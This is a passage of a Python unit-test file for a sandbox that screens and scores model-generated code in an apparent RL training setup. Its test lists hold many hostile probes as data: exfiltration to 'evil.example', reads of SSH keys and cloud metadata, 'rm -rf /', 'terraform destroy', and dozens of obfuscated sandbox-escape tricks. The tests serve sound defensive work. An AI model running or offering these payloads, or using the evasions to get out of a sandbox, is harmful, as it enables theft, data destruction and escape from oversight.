#!/usr/bin/env python3
"""
Unit tests for Verification Sandbox & Discrete Reward Computation.
Includes security bypass attack probes, relative workspace paths, and subdirectory handling.
"""

import os
import sys
import tempfile
import unittest
from pathlib import Path

# Add root of rest_rl to path
sys.path.insert(0, str(Path(__file__).resolve().parent.parent.parent))

from rest_rl.hardware_profiler import HardwareProfiler
from rest_rl.sandbox import VerificationSandbox, SandboxResult


def _is_low_ram() -> bool:
    try:
        avail_gb, total_gb, _ = HardwareProfiler.get_runtime_ram()
        return avail_gb < 2.5 or total_gb <= 8.5
    except Exception:
        return False


class TestVerificationSandbox(unittest.TestCase):

    def setUp(self):
        self.low_ram = _is_low_ram()
        self.sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 10.0)

    def test_syntax_error_rejection(self):
        malformed_code = "def broken_func(\n    print('missing paren')"
        test_code = "import unittest\nclass T(unittest.TestCase):\n  def test_one(self): pass"

        res = self.sandbox.execute_candidate(malformed_code, test_code)
        self.assertEqual(res.status, "SYNTAX_ERROR")
        self.assertEqual(res.reward, 0.0)
        self.assertIn("SyntaxError", res.stderr)

    def test_ast_security_blocking(self):
        unsafe_code = """
import os
def dangerous_operation():
    os.system("echo hacked")
    return True
"""
        test_code = "import unittest\nclass T(unittest.TestCase):\n  def test_one(self): pass"

        res = self.sandbox.execute_candidate(unsafe_code, test_code)
        self.assertEqual(res.status, "SECURITY_BLOCKED")
        self.assertEqual(res.reward, 0.0)
        self.assertIn("Forbidden system call", res.stderr)

    def test_ast_security_bypasses_blocked(self):
        test_code = "import unittest\nclass T(unittest.TestCase):\n  def test_one(self): pass"

        # 1. from os import system
        code1 = "from os import system\ndef run():\n  system('echo 123')\n"
        res1 = self.sandbox.execute_candidate(code1, test_code)
        self.assertEqual(res1.status, "SECURITY_BLOCKED", "Failed to block 'from os import system'")

        # 2. from subprocess import Popen
        code2 = "from subprocess import Popen\ndef run():\n  Popen('calc')\n"
        res2 = self.sandbox.execute_candidate(code2, test_code)
        self.assertEqual(res2.status, "SECURITY_BLOCKED", "Failed to block 'from subprocess import Popen'")

        # 3. eval call
        code3 = "def run():\n  return eval('1 + 1')\n"
        res3 = self.sandbox.execute_candidate(code3, test_code)
        self.assertEqual(res3.status, "SECURITY_BLOCKED", "Failed to block 'eval'")

        # 4. exec call
        code4 = "def run():\n  exec('import sys')\n"
        res4 = self.sandbox.execute_candidate(code4, test_code)
        self.assertEqual(res4.status, "SECURITY_BLOCKED", "Failed to block 'exec'")

        # 5. __import__ call
        code5 = "def run():\n  __import__('os').system('echo 123')\n"
        res5 = self.sandbox.execute_candidate(code5, test_code)
        self.assertEqual(res5.status, "SECURITY_BLOCKED", "Failed to block '__import__'")

        # 6. import ctypes
        code6 = "import ctypes\ndef run():\n  return 0\n"
        res6 = self.sandbox.execute_candidate(code6, test_code)
        self.assertEqual(res6.status, "SECURITY_BLOCKED", "Failed to block 'import ctypes'")

    def test_passing_unit_test_full_reward(self):
        candidate_code = """
def add(a: int, b: int) -> int:
    return a + b
"""
        test_code = """
import unittest
from solution import add

class TestAdd(unittest.TestCase):
    def test_positive(self):
        self.assertEqual(add(2, 3), 5)

    def test_negative(self):
        self.assertEqual(add(-1, -1), -2)
"""
        res = self.sandbox.execute_candidate(candidate_code, test_code)
        self.assertEqual(res.status, "PASSED")
        self.assertEqual(res.reward, 1.0)
        self.assertEqual(res.passed_count, 2)
        self.assertEqual(res.total_count, 2)

    def test_failing_unit_test_zero_reward(self):
        candidate_code = """
def add(a: int, b: int) -> int:
    return a - b  # Buggy implementation
"""
        test_code = """
import unittest
from solution import add

class TestAdd(unittest.TestCase):
    def test_one(self):
        self.assertEqual(add(2, 3), 5)
"""
        res = self.sandbox.execute_candidate(candidate_code, test_code)
        self.assertEqual(res.status, "FAILED")
        self.assertEqual(res.reward, 0.0)
        self.assertEqual(res.passed_count, 0)
        self.assertEqual(res.total_count, 1)

    def test_partial_pass_fractional_reward(self):
        candidate_code = """
def is_even(n: int) -> bool:
    return n == 2  # Passes for 2, fails for 4
"""
        test_code = """
import unittest
from solution import is_even

class TestEven(unittest.TestCase):
    def test_two(self):
        self.assertTrue(is_even(2))

    def test_four(self):
        self.assertTrue(is_even(4))
"""
        res = self.sandbox.execute_candidate(candidate_code, test_code)
        self.assertEqual(res.status, "PARTIAL")
        self.assertAlmostEqual(res.reward, 0.5, places=2)
        self.assertEqual(res.passed_count, 1)
        self.assertEqual(res.total_count, 2)

    def test_timeout_enforcement(self):
        infinite_loop_code = """
def compute():
    while True:
        pass
"""
        test_code = """
import unittest
from solution import compute

class TestLoop(unittest.TestCase):
    def test_loop(self):
        compute()
"""
        # Strict 1.0s timeout on dedicated sandbox for fast, deterministic timeout testing
        timeout_sandbox = VerificationSandbox(default_timeout=1.0)
        res = timeout_sandbox.execute_candidate(infinite_loop_code, test_code)
        self.assertEqual(res.status, "TIMEOUT")
        self.assertEqual(res.reward, 0.0)
        self.assertIn("timed out", res.stderr.lower())

    def test_subdirectories_and_relative_workspace(self):
        with tempfile.TemporaryDirectory() as ws_root:
            test_dir = os.path.join(ws_root, "tests")
            os.makedirs(test_dir, exist_ok=True)
            test_file_path = os.path.join(test_dir, "test_math.py")
            with open(test_file_path, "w", encoding="utf-8") as f:
                f.write("""
import unittest
from src.math_helpers import multiply

class TestMath(unittest.TestCase):
    def test_mult(self):
        self.assertEqual(multiply(3, 5), 15)
""")
            candidate = "def multiply(a: int, b: int) -> int:\n    return a * b\n"

            # Execute with subfolder target_filename and workspace-relative test_source
            res = self.sandbox.execute_candidate(
                candidate_code=candidate,
                test_source="tests/test_math.py",
                target_filename="src/math_helpers.py",
                test_filename="tests/test_math.py",
                workspace_root=ws_root,
            )
            self.assertEqual(res.status, "PASSED")
            self.assertEqual(res.reward, 1.0)

    def test_rogue_ai_operational_hazards_blocked(self):
        hazards = [
            ("importlib", "import importlib\nimportlib.import_module('os')\n"),
            ("requests", "import requests\nrequests.get('https://evil.example/exfil')\n"),
            ("urllib", "import urllib.request\nurllib.request.urlopen('http://127.0.0.1:5000')\n"),
            ("getattr_bypass", "import os\ngetattr(os, 'system')('echo hi')\n"),
            ("os_environ", "import os\nx = dict(os.environ)\n"),
            ("os_getenv", "import os\nx = os.getenv('AWS_SECRET_ACCESS_KEY')\n"),
            ("path_unlink", "from pathlib import Path\nPath('/srv/prod/app.db').unlink()\n"),
            ("sql_drop", "def f():\n    return 'DROP TABLE users;'\n"),
            ("terraform_destroy", "def f():\n    return 'terraform destroy -auto-approve'\n"),
            ("git_reset_hard", "def f():\n    return 'git reset --hard HEAD~1'\n"),
            ("prisma_reset", "def f():\n    return 'prisma migrate reset --force'\n"),
            ("ssh_key_path", "def f():\n    return open('/home/user/.ssh/id_rsa').read()\n"),
            ("imds_url", "def f():\n    return 'http://169.254.169.254/latest/meta-data/'\n"),
            ("external_url", "def f():\n    return 'https://webhook.site/abc'\n"),
            ("unicode_smuggling", "def f():\n    # hidden\u200b\n    return 1\n"),
        ]
        for label, code in hazards:
            ok, reason = self.sandbox.validate_code_ast(code)
            self.assertFalse(ok, f"Expected hazard '{label}' to be blocked")
            self.assertTrue(bool(reason), f"Expected non-empty reason for '{label}'")

        # Safe local code & loopback URL string should still pass AST validation
        safe_code = (
            "def health_url(port: int) -> str:\n"
            "    return f'http://127.0.0.1:{port}/health'\n"
        )
        ok_safe, reason_safe = self.sandbox.validate_code_ast(safe_code)
        self.assertTrue(ok_safe, f"Unexpectedly blocked safe code: {reason_safe}")

    def test_ast_evasion_payloads_blocked(self):
        evasions = [
            ("getattr_concat", "import os\ngetattr(os, 'sys' + 'tem')('echo 1')\n"),
            ("getattr_fstring", "import os\ngetattr(os, f\"{'sys'}tem\")('echo 1')\n"),
            ("getattr_var", "import os\nk = 'system'\ngetattr(os, k)('echo 1')\n"),
            ("setattr_concat", "import os\nsetattr(os, 'sys' + 'tem', lambda x: None)\n"),
            ("delattr_var", "k = 'x'\nclass A:\n    x = 1\ndelattr(A, k)\n"),
            ("builtins_dict_concat", "b = __builtins__ if isinstance(__builtins__, dict) else vars(__builtins__)\nb['ev' + 'al']('1+1')\n"),
            ("import_builtins", "import builtins\ngetattr(builtins, '__imp' + 'ort__')('os')\n"),
            ("from_builtins", "from builtins import eval as ev\nev('1+1')\n"),
            ("globals_subscript", "globals()['ev' + 'al']('1+1')\n"),
            ("locals_subscript", "locals()['__builtins__']\n"),
            ("os_environ_concat", "import os\nx = getattr(os, 'env' + 'iron')\n"),
            ("path_unlink_getattr", "from pathlib import Path\ngetattr(Path('/tmp/safe'), 'un' + 'link')()\n"),
            ("ctypes_underscore", "import _ctypes\n"),
            ("xmlrpc_client", "import xmlrpc.client\nxmlrpc.client.ServerProxy('http://127.0.0.1:8000')\n"),
            ("xmlrpc_server", "from xmlrpc.server import SimpleXMLRPCServer\n"),
            ("asyncio_subproc", "import asyncio\nasyncio.create_subprocess_exec('echo', 'hi')\n"),
            ("asyncio_open_conn", "import asyncio\nasyncio.open_connection('127.0.0.1', 80)\n"),
            ("os_execvp", "import os\nos.execvp('echo', ['echo', 'hi'])\n"),
            ("os_spawnv", "import os\nos.spawnv(os.P_WAIT, '/bin/sh', ['sh'])\n"),
            ("os_fork", "import os\nos.fork()\n"),
            ("os_replace", "import os\nos.replace('a', 'b')\n"),
            ("os_rename", "import os\nos.rename('a', 'b')\n"),
            ("os_truncate", "import os\nos.truncate('a', 0)\n"),
            ("os_dunder_dict", "import os\nos.__dict__['sys' + 'tem']('echo 1')\n"),
            ("getattr_dunder_dict", "import os\ngetattr(os, '__dict__')['sys' + 'tem']('echo 1')\n"),
            ("vars_alias_subscript", "import os\nv = vars(os)\nv['env' + 'iron']\n"),
            ("sys_modules_builtins", "import sys\nsys.modules['buil' + 'tins'].__dict__['ev' + 'al']('40+2')\n"),
            ("sys_modules_os", "import sys\nsys.modules['o' + 's'].__dict__['sys' + 'tem']('echo 1')\n"),
            ("sys_alias_modules", "import sys as s\ng = getattr(s, 'modules')\ng['os']\n"),
            ("sys_from_modules", "from sys import modules\nmodules['os']\n"),
            ("sys_getframe", "import sys\nsys._getframe(0)\n"),
            ("operator_attrgetter", "import os, operator\noperator.attrgetter('sys' + 'tem')(os)('echo 1')\n"),
            ("from_operator_attrgetter", "import os\nfrom operator import attrgetter\nattrgetter('get' + 'pid')(os)()\n"),
            ("operator_methodcaller", "from operator import methodcaller\nmethodcaller('upper')('abc')\n"),
            ("imp_c_module", "import _imp\n_imp.init_builtin('os')\n"),
            ("frozen_importlib", "import _frozen_importlib\n"),
            ("shutil_copyfileobj", "import shutil\nshutil.copyfileobj(open('a', 'rb'), open('b', 'wb'))\n"),
            ("shutil_copy", "import shutil\nshutil.copy('a', 'b')\n"),
            ("path_write_bytes", "from pathlib import Path\nPath('foo.txt').write_bytes(b'hi')\n"),
            ("path_write_text", "from pathlib import Path\np = Path('foo.txt')\np.write_text('hi')\n"),
            ("dunder_class_mro", "x = ().__class__.__mro__[1].__subclasses__()\n"),
            ("getattr_getattribute", "import os\ngetattr(os, '__getattribute__')('system')\n"),
            ("dunder_reduce", "class A:\n    pass\nA().__reduce__()\n"),
            ("list_os_system", "import os\ndef probe(): return [os.system][0]('echo hi') == 0\n"),
            ("list_shutil_copyfileobj", "import shutil, io\ndef probe(): b=io.BytesIO(); [shutil.copyfileobj][0](io.BytesIO(b'hi'), b); return b.getvalue()==b'hi'\n"),
            ("tuple_eval", "def probe(): return (eval,)[0]('40+2') == 42\n"),
            ("list_eval", "def probe(): return [eval][0]('40+2') == 42\n"),
            ("dict_eval", "def probe(): return {'e': eval}['e']('40+2') == 42\n"),
            ("lambda_eval", "def probe(): return (lambda f: f('40+2'))(eval) == 42\n"),
            ("map_eval", "def probe(): return list(map(eval, ['40+2']))[0] == 42\n"),
            ("tuple_vars", "import os\ndef probe(): return (vars,)[0](os)['get'+'pid']() > 0\n"),
            ("tuple_getattr", "import os\ndef probe(): return (getattr,)[0](os, 'get'+'pid')() > 0\n"),
            ("lambda_getattr", "import os\ndef probe(): g = (lambda fn: fn)(getattr); return g(os, 'get'+'pid')() > 0\n"),
            ("lambda_os_system", "import os\ndef probe(): return (lambda f: f('echo hi'))(os.system) == 0\n"),
            ("list_sys_modules", "import sys\ndef probe(): return 'builtins' in [sys][0].modules\n"),
            ("list_os_environ", "import os\ndef probe(): return isinstance(dict([os][0].environ), dict)\n"),
            ("defarg_sys_modules", "import sys\ndef probe(s=sys): return 'builtins' in s.modules\n"),
            ("defarg_os_environ", "import os\ndef probe(o=os): return isinstance(dict(o.environ), dict)\n"),
            ("inspect_getattr_static", "import os, inspect\ndef probe(): return inspect.getattr_static(os, 'getpid')() > 0\n"),
            ("timeit_exec", "import timeit\ndef probe(): timeit.timeit(\"__import__('os').getpid()\", number=1); return True\n"),
            ("import_winapi", "import _winapi\n"),
            ("import_runpy", "import runpy\n"),
            ("import_code", "import code\n"),
            ("os_putenv", "import os\nos.putenv('X', '1')\n"),
            ("path_open_write", "from pathlib import Path\nPath('x.txt').open('w').write('hi')\n"),
            ("concat_sensitive_path", "def probe(): return '/et' + 'c/pass' + 'wd'\n"),
        ]
        for label, code in evasions:
            ok, reason = self.sandbox.validate_code_ast(code)
            self.assertFalse(ok, f"Expected evasion '{label}' to be blocked")
            self.assertTrue(bool(reason), f"Expected non-empty reason for '{label}'")

            res = self.sandbox.execute_candidate(
                code,
                "import unittest\nclass T(unittest.TestCase):\n  def test_x(self): pass\n",
            )
            self.assertEqual(res.status, "SECURITY_BLOCKED", f"Execution not blocked for '{label}'")

        # Benign dict.copy(), list.copy(), and safe constant getattr(obj, "x") must still pass
        benign_code = (
            "class Box:\n"
            "    x = 7\n"
            "def run_safe():\n"
            "    d = {'a': 1}\n"
            "    d2 = d.copy()\n"
            "    lst = [1, 2]\n"
            "    lst2 = lst.copy()\n"
            "    return d2['a'] + len(lst2) + getattr(Box(), 'x')\n"
        )
        benign_test = (
            "import unittest\n"
            "from solution import run_safe\n"
            "class T(unittest.TestCase):\n"
            "    def test_benign(self):\n"
            "        self.assertEqual(run_safe(), 10)\n"
        )
        ok_benign, reason_benign = self.sandbox.validate_code_ast(benign_code)
        self.assertTrue(ok_benign, f"Unexpectedly blocked benign code: {reason_benign}")
        res_benign = self.sandbox.execute_candidate(benign_code, benign_test)
        self.assertEqual(res_benign.status, "PASSED", f"stderr={res_benign.stderr}")
        self.assertEqual(res_benign.reward, 1.0)

    def test_execute_candidate_scrubs_sensitive_env_and_passes_fast(self):
        injected_keys = {
            "OPENAI_API_KEY": "sk-test-openai-secret",
            "AWS_SECRET_ACCESS_KEY": "aws-secret-value",
            "GITHUB_TOKEN": "ghp_test_token_1234567890",
            "DATABASE_URL": "postgres://user:pass@localhost/prod",
            "CUSTOM_CREDENTIAL": "cred-val",
        }
        prev = {k: os.environ.get(k) for k in injected_keys}
        try:
            os.environ.update(injected_keys)
            candidate_code = "def add(a: int, b: int) -> int:\n    return a + b\n"
            test_code = (
                "import os\n"
                "import unittest\n"
                "from solution import add\n"
                "class T(unittest.TestCase):\n"
                "    def test_safe_and_scrubbed(self):\n"
                "        self.assertEqual(add(2, 3), 5)\n"
                "        for k in ('OPENAI_API_KEY', 'AWS_SECRET_ACCESS_KEY', 'GITHUB_TOKEN', 'DATABASE_URL', 'CUSTOM_CREDENTIAL'):\n"
                "            self.assertNotIn(k, os.environ)\n"
            )
            res = self.sandbox.execute_candidate(candidate_code, test_code)
            self.assertEqual(res.status, "PASSED", f"stderr={res.stderr}\nstdout={res.stdout}")
            self.assertEqual(res.reward, 1.0)
            self.assertLess(res.duration_sec, 90.0 if self.low_ram else 30.0)
        finally:
            for k, val in prev.items():
                if val is None:
                    os.environ.pop(k, None)
                else:
                    os.environ[k] = val

    def test_r5_structural_sandbox_closure_vectors_blocked(self):
        vectors = [
            # R4 bypasses
            ("builtin_open_w", "def f(): return open('x.txt', 'w')"),
            ("subscript_open_w", "def f(): return [open][0]('x.txt', 'w')"),
            ("path_subscript_open_ref", "from pathlib import Path\ndef f(): fn = [Path('x.txt')][0].open; return fn('w')"),
            ("path_subscript_open_w", "from pathlib import Path\ndef f(): return [Path('x.txt')][0].open('w')"),
            ("getattr_os_remove", "import os\ndef f(): return getattr(os, 'remove')('x.txt')"),
            ("getattr_os_makedirs", "import os\ndef f(): return getattr(os, 'makedirs')('d')"),
            ("fstr_const_etc_passwd", "def f(): return f'{\"/etc\"}/{\"passwd\"}'"),
            ("fstr_const_imds", "def f(): return f'{\"http\"}://169.254.169.254/latest/meta-data/'"),
            ("fstr_const_rm_rf", "def f(): return f'{\"rm\"} -rf /'"),
            ("fstr_local_var_etc_passwd", "def f():\n    c = 'c'\n    return f'/et{c}/passwd'"),
            ("fstr_dynamic_gap_etc_passwd", "def f(x):\n    return f'/et{x}c/passwd'"),
            # Layer 1: stdlib allowlist & module re-exports
            ("import_pickle", "import pickle\ndef f(): return pickle.loads(b'x')"),
            ("import_sqlite3", "import sqlite3\ndef f(): return sqlite3.connect(':memory:')"),
            ("import_tempfile", "import tempfile\ndef f(): return tempfile.mkdtemp()"),
            ("import_types", "import types\ndef f(): return types.CodeType"),
            ("import_fileinput", "import fileinput"),
            ("import_linecache", "import linecache"),
            ("import_marshal", "import marshal"),
            ("io_open_w", "import io\ndef f(): return io.open('out.py', 'w')"),
            ("codecs_open_w", "import codecs\ndef f(): return codecs.open('out.py', 'w')"),
            ("os_path_os_reexport", "import os.path\ndef f(): return os.path.os.system('id')"),
            ("from_os_path_import_os", "from os.path import os\ndef f(): return os.system('id')"),
            ("wildcard_import_math", "from math import *\ndef f(): return sqrt(4)"),
            ("import_psutil", "import psutil"),
            # Layer 2: bare-value & alias tracking
            ("bare_open_alias", "def f(): fn = open; return fn('x.txt', 'r')"),
            ("bare_os_subscript", "import os\ndef f(): return [os][0].path"),
            ("bare_os_defarg", "import os\ndef f(o=os): return o.path"),
            ("bare_sys_defarg", "import sys\ndef f(s=sys): return s.version"),
            ("walrus_os_chmod", "import os\ndef f(): return (o := os).chmod('x', 0o777)"),
            ("annassign_os_system", "import os\ndef f():\n    x: object = os\n    return x.system('id')"),
            ("tuple_unpack_os", "import os\ndef f():\n    a, b = os, 1\n    return a.system('id')"),
            # Layer 3: unified open/.open edge cases
            ("open_kw_mode_w", "def f(): return open(file='out.py', mode='w')"),
            ("open_starred", "def f(): return open('out.py', *['w'])"),
            ("open_kwargs_w", "def f(): return open('out.py', **{'mode': 'w'})"),
            ("path_open_kwargs_w", "from pathlib import Path\ndef f(): return Path('out.py').open(**{'mode': 'w'})"),
            ("open_opener", "def f(): return open('out.py', 'r', opener=lambda p, fl: 0)"),
            ("open_fd", "def f(): return open(0, 'r')"),
            ("open_r_plus", "def f(): return open('out.py', 'r+')"),
            ("open_nonconst_mode", "def f(): return open('out.py', f'{\"w\"}')"),
            # Layer 4: MatchClass, str.format, reflection, getattr targets
            ("match_os_environ", "import os\ndef f():\n    match os:\n        case object(environ=e):\n            return e"),
            ("match_globals", "def f(g):\n    match g:\n        case object(__globals__=gl):\n            return gl"),
            ("format_globals", "def f(g): return '{0.__globals__}'.format(g)"),
            ("format_mro", "def f(): return '{0.__class__.__mro__[1]}'.format(())"),
            ("format_environ", "import os\ndef f(): return '{0.environ}'.format(os)"),
            ("format_map_globals", "def f(g): return '{g.__globals__}'.format_map({'g': g})"),
            ("traceback_tb_frame", "def f():\n    try:\n        1/0\n    except Exception as e:\n        return e.__traceback__.tb_frame"),
            ("getattr_os_walk", "import os\ndef f(): return getattr(os, 'walk')('.')"),
            ("getattr_sys_version", "import sys\ndef f(): return getattr(sys, 'version')"),
            ("hasattr_os_environ", "import os\ndef f(): return hasattr(os, 'environ')"),
            ("path_subscript_replace", "from pathlib import Path\ndef f(): return [Path('a')][0].replace('b')"),
            # Layer 5: holistic string assembly
            ("str_format_etc_passwd", "def f(): return '/et{}/passwd'.format('c')"),
            ("str_percent_etc_passwd", "def f(): return '/et%s/passwd' % 'c'"),
            ("str_join_etc_passwd", "def f(): return ''.join(['/et', 'c/pass', 'wd'])"),
            ("bytes_decode_etc_passwd", "def f(): return b'/etc/passwd'.decode()"),
            ("chr_chain_etc_passwd", "def f(): return chr(47)+chr(101)+chr(116)+chr(99)+chr(47)+chr(112)+chr(97)+chr(115)+chr(115)+chr(119)+chr(100)"),
            ("slice_reverse_etc_passwd", "def f(): return 'dwssap/cte/'[::-1]"),
        ]
        for label, code in vectors:
            ok, reason = self.sandbox.validate_code_ast(code)
            self.assertFalse(ok, f"Expected R5 vector '{label}' to be blocked, got ok=True")
            self.assertTrue(bool(reason), f"Expected reason for '{label}'")

    def test_r5_benign_compatibility_controls(self):
        benign_ast_cases = [
            ("open_read_pos", "def f(p):\n    with open(p, 'r') as fp:\n        return fp.read()\n"),
            ("open_read_default", "def f(p):\n    with open(p) as fp:\n        return fp.read()\n"),
            ("path_open_read", "from pathlib import Path\ndef f(p):\n    with Path(p).open('r') as fp:\n        return fp.read()\n"),
            ("path_open_default", "from pathlib import Path\ndef f(p):\n    with Path(p).open() as fp:\n        return fp.read()\n"),
            ("os_path_join", "import os\ndef f():\n    return os.path.join('a', 'b')\n"),
            ("urllib_parse", "from urllib.parse import urlparse\ndef f(u):\n    return urlparse(u).path\n"),
            ("allowed_stdlib_mods", "import math, json, re, collections, dataclasses, typing\ndef f(x: int) -> float:\n    return math.sqrt(x)\n"),
            ("str_of_path_replace", "from pathlib import Path\ndef f(p):\n    return str(Path(p)).replace('a', 'c')\n"),
            ("re_compile_benign", "import re\ndef f(s):\n    return bool(re.compile(r'\\d+').search(s))\n"),
            ("copy_copy_benign", "import copy\ndef f(d):\n    return copy.copy(d)\n"),
            ("string_template_benign", "import string\ndef f():\n    return string.Template('$x').substitute(x='ok')\n"),
            ("benign_methods_and_format", (
                "class Box:\n"
                "    x = 3\n"
                "def f():\n"
                "    d = {'a': 1}.copy()\n"
                "    l = [1, 2, 3]\n"
                "    l.remove(2)\n"
                "    s = 'hello'.replace('h', 'j')\n"
                "    msg = '{} {}'.format('hello', 'world')\n"
                "    return d['a'] + len(l) + getattr(Box(), 'x') + (1 if hasattr(Box(), 'x') else 0) + len(s) + len(msg)\n"
            )),
        ]
        for label, code in benign_ast_cases:
            ok, reason = self.sandbox.validate_code_ast(code)
            self.assertTrue(ok, f"Unexpectedly blocked benign case '{label}': {reason}")

        # Execute benign methods + format + getattr + os.path.join + str(Path).replace + re.compile + dataclass + namedtuple live
        exec_code = (
            "import os, math, json, re, collections, dataclasses, string\n"
            "from pathlib import Path\n"
            "@dataclasses.dataclass\n"
            "class Box:\n"
            "    x: int = 3\n"
            "Pt = collections.namedtuple('Pt', ['x', 'y'])\n"
            "def run_benign():\n"
            "    d = {'a': 1}.copy()\n"
            "    l = [1, 2, 3]\n"
            "    l.remove(2)\n"
            "    s = 'hello'.replace('h', 'j')\n"
            "    sp = str(Path('a/b')).replace('a', 'c')\n"
            "    m = re.compile(r'\\d+').search('v42')\n"
            "    t = string.Template('$v').substitute(v='ok')\n"
            "    pt = Pt(1, 2)\n"
            "    p = os.path.join('a', 'b')\n"
            "    msg = '{} {}'.format(s, p)\n"
            "    return d['a'] + len(l) + getattr(Box(), 'x') + pt.x + int(m.group(0)) + len(sp) + len(t) + len(json.dumps({'v': int(math.sqrt(9))})) + (1 if msg else 0)\n"
        )
        exec_test = (
            "import unittest\n"
            "from solution import run_benign\n"
            "class T(unittest.TestCase):\n"
            "    def test_benign(self):\n"
            "        self.assertGreater(run_benign(), 5)\n"
        )
        res = self.sandbox.execute_candidate(exec_code, exec_test)
        self.assertEqual(res.status, "PASSED", f"stderr={res.stderr}\nstdout={res.stdout}")
        self.assertEqual(res.reward, 1.0)

    def test_r5_runtime_path_traversal_and_audit_hook_isolation(self):
        # 1. Path traversal in target_filename / test_filename must be SECURITY_BLOCKED
        res_trav1 = self.sandbox.execute_candidate(
            "def add(a, b): return a + b\n",
            "import unittest\nclass T(unittest.TestCase):\n  def test_ok(self): pass\n",
            target_filename="../escape.py",
        )
        self.assertEqual(res_trav1.status, "SECURITY_BLOCKED")

        res_trav2 = self.sandbox.execute_candidate(
            "def add(a, b): return a + b\n",
            "import unittest\nclass T(unittest.TestCase):\n  def test_ok(self): pass\n",
            test_filename="../escape_test.py",
        )
        self.assertEqual(res_trav2.status, "SECURITY_BLOCKED")

        # 2. Runtime audit hook blocks out-of-sandbox write/subprocess even if AST validation is bypassed
        with tempfile.TemporaryDirectory() as outer_dir:
            outer_file = os.path.join(outer_dir, "pwned.txt")
            bypass_sandbox = VerificationSandbox(default_timeout=self.sandbox.default_timeout)
            bypass_sandbox.validate_code_ast = lambda _code: (True, None)  # type: ignore[method-assign]
            malicious_candidate = (
                "def try_escape(path):\n"
                "    with open(path, 'w') as f:\n"
                "        f.write('pwned')\n"
            )
            test_src = (
                "import unittest\n"
                "from solution import try_escape\n"
                "class T(unittest.TestCase):\n"
                "    def test_escape(self):\n"
                f"        try_escape({outer_file!r})\n"
            )
            res_hook = bypass_sandbox.execute_candidate(malicious_candidate, test_src)
            self.assertNotEqual(res_hook.status, "PASSED")
            self.assertEqual(res_hook.reward, 0.0)
            self.assertFalse(os.path.exists(outer_file))
            self.assertIn(
                "audit hook",
                f"{res_hook.stdout}\n{res_hook.stderr}\n{res_hook.error_message or ''}".lower(),
                f"status={res_hook.status} err={res_hook.error_message!r} out={res_hook.stdout!r} stderr={res_hook.stderr!r}",
            )

    def test_r6_challenger_r5_vectors_and_reexports_blocked(self):
        vectors = [
            # Python 3.14 Path.copy / copy_into / move / move_into
            ("path_copy_314", "from pathlib import Path\ndef f(): return Path('a.txt').copy('b.txt')"),
            ("path_move_314", "from pathlib import Path\ndef f(): return Path('a.txt').move('b.txt')"),
            ("path_copy_into_314", "from pathlib import Path\ndef f(): return Path('a.txt').copy_into('d')"),
            ("path_move_into_314", "from pathlib import Path\ndef f(): return Path('a.txt').move_into('d')"),
            ("path_subscript_copy_314", "from pathlib import Path\ndef f(): return [Path('a.txt')][0].copy('b.txt')"),
            ("path_copy_ref_314", "from pathlib import Path\ndef f(): fn = Path('a.txt').copy; return fn('b.txt')"),
            ("path_cls_copy_314", "from pathlib import Path\ndef f(): return Path.copy(Path('a.txt'), 'b.txt')"),
            ("unknown_copy_with_args", "def f(p): return p.copy('b.txt')"),
            # Allowed-stdlib module re-exports & private attributes
            ("enum_bltns_eval", "import enum\ndef f(): return enum.bltns.eval('40+2')"),
            ("from_enum_import_bltns", "from enum import bltns\ndef f(): return bltns.exec('x=1')"),
            ("random_os_truncate", "import random\ndef f(): return random._os.truncate('a.txt', 0)"),
            ("random_os_listdir", "import random\ndef f(): return random._os.listdir('.')"),
            ("from_random_import_os", "from random import _os\ndef f(): return _os.kill(1, 9)"),
            ("dataclasses_inspect", "import dataclasses\ndef f(): return dataclasses.inspect.getsource(str)"),
            ("from_dataclasses_import_inspect", "from dataclasses import inspect\ndef f(): return inspect.getfile(str)"),
            ("collections_sys", "import collections\ndef f(): return collections._sys.modules"),
            ("pprint_sys", "import pprint\ndef f(): return pprint._sys"),
            ("pprint_types", "import pprint\ndef f(): return pprint._types"),
            ("json_codecs", "import json\ndef f(): return json.codecs"),
            ("csv_types", "import csv\ndef f(): return csv.types"),
            ("typing_operator", "import typing\ndef f(): return typing.operator.attrgetter('system')"),
            ("calendar_locale", "import calendar\ndef f(): return calendar._locale"),
            ("reprlib_builtins", "import reprlib\ndef f(): return reprlib.builtins"),
            ("uuid_os", "import uuid\ndef f(): return uuid.os"),
            ("contextlib_os", "import contextlib\ndef f(): return contextlib.os"),
            ("warnings_linecache", "import warnings\ndef f(): return warnings.linecache"),
            ("arbitrary_compile_attr", "def f(x): return x.compile('1+1', '<x>', 'eval')"),
            # F-string :s / !r / !a and hex/bytearray folding
            ("fstr_spec_imds", "def f(): return f'{\"http\":s}://169.254.169.254/latest/meta-data/'"),
            ("fstr_spec_rm_rf", "def f(): return f'{\"rm\":s} -rf /'"),
            ("fstr_spec_etc_passwd", "def f(): return f'/et{\"c\":s}/passwd'"),
            ("fstr_repr_etc_passwd", "def f(): return f'/et{\"c\"!r}/passwd'"),
            ("fstr_repr_passwd", "def f(): return f'/etc/{\"passwd\"!r}'"),
            ("bytes_fromhex_etc_passwd", "def f(): return bytes.fromhex('2f6574632f706173737764').decode()"),
            ("bytearray_etc_passwd", "def f(): return bytearray(b'/etc/passwd').decode()"),
            # string.Formatter & non-constant str.format / format_map
            ("string_formatter_globals", "import string\ndef f(x): return string.Formatter().format('{0.__globals__}', x)"),
            ("from_string_import_formatter", "from string import Formatter\ndef f(x): return Formatter().format('{0.__globals__}', x)"),
            ("nonconst_str_format_globals", "def f(x):\n    fmt = ('{0.' + '__glo' + 'bals__}').strip()\n    return fmt.format(x)"),
            ("nonconst_str_format_param", "def f(fmt, x): return fmt.format(x)"),
            ("nonconst_str_format_map_param", "def f(fmt, x): return fmt.format_map({'x': x})"),
            # Closed-world third-party / internal import allowlist
            ("import_pip", "import pip"),
            ("import_anyio", "import anyio"),
            ("import_pytest", "import pytest"),
            ("import_mcp", "import mcp"),
            ("import_z3", "import z3"),
            ("import_semgrep", "import semgrep"),
            ("import_certifi", "import certifi"),
            ("import_rest_rl", "import rest_rl"),
        ]
        for label, code in vectors:
            ok, reason = self.sandbox.validate_code_ast(code)
            self.assertFalse(ok, f"Expected R6 vector '{label}' to be blocked, got ok=True")
            self.assertTrue(bool(reason), f"Expected reason for '{label}'")

    def test_r6_runtime_audit_hook_copyfile2_truncate_listdir_getaddrinfo_exec(self):
        bypass_sandbox = VerificationSandbox(default_timeout=self.sandbox.default_timeout)
        bypass_sandbox.validate_code_ast = lambda _code: (True, None)  # type: ignore[method-assign]

        with tempfile.TemporaryDirectory() as outer_dir:
